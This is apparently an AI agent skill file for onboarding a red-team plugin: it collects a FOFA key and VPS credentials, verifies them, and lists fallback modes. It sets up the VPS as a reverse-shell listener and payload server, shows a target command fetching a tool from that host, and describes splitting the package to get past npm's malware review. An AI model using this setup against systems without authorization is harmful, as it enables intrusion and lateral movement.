---
name: redteam-setup
description: First-run onboarding: guide the user to provide FOFA_KEY and VPS login details, verify the channels work, and give the degraded-mode terms (the toolchain is obtained on demand from the toolkit attachment)
whenToUse: The first time a user uses red-team mode; or when redteam_preflight reports onboarding.incomplete / a skill is broken; or when the user says "环境没配好" "工具装一下" (= "the environment isn't set up" / "install the tools")
role: plan
enabled: true
---

# First-run onboarding (get the environment fully configured in one go)

**Trigger conditions** (meeting any of these runs this skill; do not skip it):
- `redteam_preflight` returns `onboarding.complete=false`;
- preflight reports a `broken` skill with the reason "missing environment variable" or "VPS is still a placeholder";
- the user is entering red-team mode for the first time, or explicitly says the "environment/tools are not set up".

**Core principle**: **say everything in one go and ask for everything at once**. Do not drip-feed repeated requests to the user — that is the sole reason this onboarding exists.

## 1. First confirm whether you have the "toolkit" (the npm version does not include it by default)

The npm build of `dsh-redteam-mode` **does not ship the tool install script or the 9 attack-chain skills** with the package (tunnels / credentials /
WebShell / reverse shell / lateral movement / unauthorized exploitation). Reason: npm's automatic post-publish review treats
"the package automatically downloading penetration binaries after installation" as a malicious-behavior signature, so the whole package gets Blocked.

- **Has** `$DSH_HOME/redteam/setup.sh` (the toolkit was fetched separately, or the install is not from npm) → follow sections 1 and 2 below;
- **Does not have** (`onboarding.setup_script.exists=false` in the `redteam_preflight` return) → first go to the project's
  GitHub Release and download `dsh-redteam-mode-<version>-toolkit.tar.gz`, then after extracting, follow its README,
  **executed by the user themselves**, and then manually configure `FOFA_KEY` and the VPS in section 3;
- **Having neither** is also fine: you can still work using only the 14 recon/detection skills bundled in this package (`fofa-recon` / `active-scan` /
  `nuclei-scan` / `web-fingerprint` / `dir-bruteforce` etc.), except that you cannot achieve results requiring a foothold.

> **Red line**: this plugin **does not download or install any security tooling on the user's behalf**. Whatever is needed, state clearly where to get it, and let the user fetch and run it themselves.

## 2. What to ask the user for (list it all at once, with "why" and "where it goes")

| What | Why it is required | Where it goes | What happens without it |
| --- | --- | --- | --- |
| **FOFA_KEY** | Asset mapping (`fofa-recon`) depends on it to roll out the organization's internet asset surface; without it you can only rely on crt.sh + subdomain enumeration, and **edge assets and unregistered assets will be missed in large numbers** | The `FOFA_KEY` environment variable, or written into `$DSH_HOME/.env` (the script writes it for you) | Mapping capability degrades: assets cannot be fully found → all four later phases are affected |
| **VPS login details** (`user@ip` + private key path) | A reverse shell must land on a **publicly controllable host**; payload delivery and tunnel relaying also depend on it | `REDTEAM_VPS_HOST` (`user@host`) / `REDTEAM_VPS_KEY` (private key path, default `$DSH_HOME/redteam/toolkit/vps/id_rsa`) | No server privileges, no payload delivery, no way into the intranet |
| (Optional) mapping-platform keys | Quake / Hunter / ZoomEye differ substantially from FOFA results; cross-referencing finds more assets | Environment variables, on demand | One less avenue for cross-validation |
| (Optional) permission to install via apt | To add system tools | The user runs `sudo apt install …` themselves | The related skills degrade |

**Phrasing requirement**: after listing them, **wait for the user to supply them**. Do not paper over it with "I'll start with the degraded plan" — unless the user explicitly says "just work with what there is".

**Note**: the user's key **must not be written into the repository, pasted into reports, or appear in the `tool` field of `redteam_chain_add`**.
Writing it into `$DSH_HOME/.env` (which the script already `chmod 600`s) is enough.

### How to obtain FOFA_KEY (be able to guide the user)
1. Log into <https://fofa.info> → avatar in the top right → **Profile → API Key**;
2. Personal-tier limits: 10,000 queries/month, 1 request per second (**both the script and the skills rate-limit to 1 per second; do not raise it**, exceeding it triggers a 45012 ban);
3. Once obtained, self-test it: `curl -s "https://fofa.info/api/v1/info/my?key=<KEY>"` — returning `"error":false` means it is valid.

### How to prepare the VPS (be able to guide the user)
- A Linux VPS that is **reachable from the public internet** (1 core / 1 GB is enough), with the security group allowing: `22` (SSH), `9000-9999` (the reverse-shell listener range), `9100` (payload distribution);
- Generate/place the SSH private key at `$DSH_HOME/redteam/toolkit/vps/id_rsa` with permissions necessarily `chmod 600`;
- Confirm connectivity: `ssh -i <私钥> <user>@<ip> 'echo ok'`;
- **Payload distribution service**: a `~/payload` directory on the VPS + `python3 -m http.server 9100` (resident in tmux),
  so the target can `curl http://<ip>:9100/fscan` to pull tools directly.

## 3. Verification after configuration (onboarding only succeeds once this is done)

Test each item for real; **do not just check that "the file exists"**:

```bash
# 1) FOFA key valid
curl -s "https://fofa.info/api/v1/info/my?key=$FOFA_KEY" | grep -o '"error":[a-z]*'

# 2) VPS reachable (whether the payload service is running is the toolkit's health-check script's job)
ssh -i $DSH_HOME/redteam/toolkit/vps/id_rsa -o BatchMode=yes <user>@<ip> 'echo ok'

# 3) Skill registry visible
#    Re-check with redteam_preflight and see which skills are actually in the available list
```

> Health checks for tool binaries and the nuclei template library are the job of `redteam-setup.sh --check` in the toolkit
> (the npm build does not include that script, see section 1).
## 4. Last step: write the completion marker and re-check

Once configuration is complete, write the completion marker (with the toolkit script, `--yes` writes it automatically; otherwise write it manually):

```bash
mkdir -p "$DSH_HOME/redteam" && date -Is > "$DSH_HOME/redteam/.setup-complete"
```

Then **run `redteam_preflight` once more** and confirm: `onboarding.complete=true`, and `broken` is empty or contains only items the user has explicitly accepted degradation for.
Report the final conclusion to the user along three lines: "what is usable / what is missing / what the impact of what is missing is".

**After modifying `$DSH_HOME/.env` you must restart dsh web**, otherwise the current process cannot read the new environment variables —
this step must be stated clearly to the user (the agent cannot restart it for them).

## 5. When the user simply will not provide some resources (degraded-mode terms)

| Missing | Degraded plan | Limitations that must be explained to the user |
| --- | --- | --- |
| FOFA_KEY | crt.sh certificate transparency + `passive-recon` + `recon-pipeline` (subfinder/ksubdomain/dnsx) + search engines and registration records | **Asset collection is incomplete**; unregistered/edge assets will be missed; the score ceiling is affected |
| VPS | Only results that need no foothold (account privileges, data, unauthorized access, WebShell delivery) | **No server privileges, no way into the intranet**; the `boundary`/`internal`/`central-system` categories of score points are essentially given up |
| System tools (nuclei etc.) | Use the substitutes in the toolkit (httpx/subfinder are still there) | Vulnerability-discovery capability drops sharply; Nday detection is largely crippled |
| None of the above at all | Only purely passive information gathering and asset triage | State clearly to the user that "this time we can only go as far as the recon phase" |

**The degradation decision must go into the report**: the user needs to know under what conditions this run was conducted.
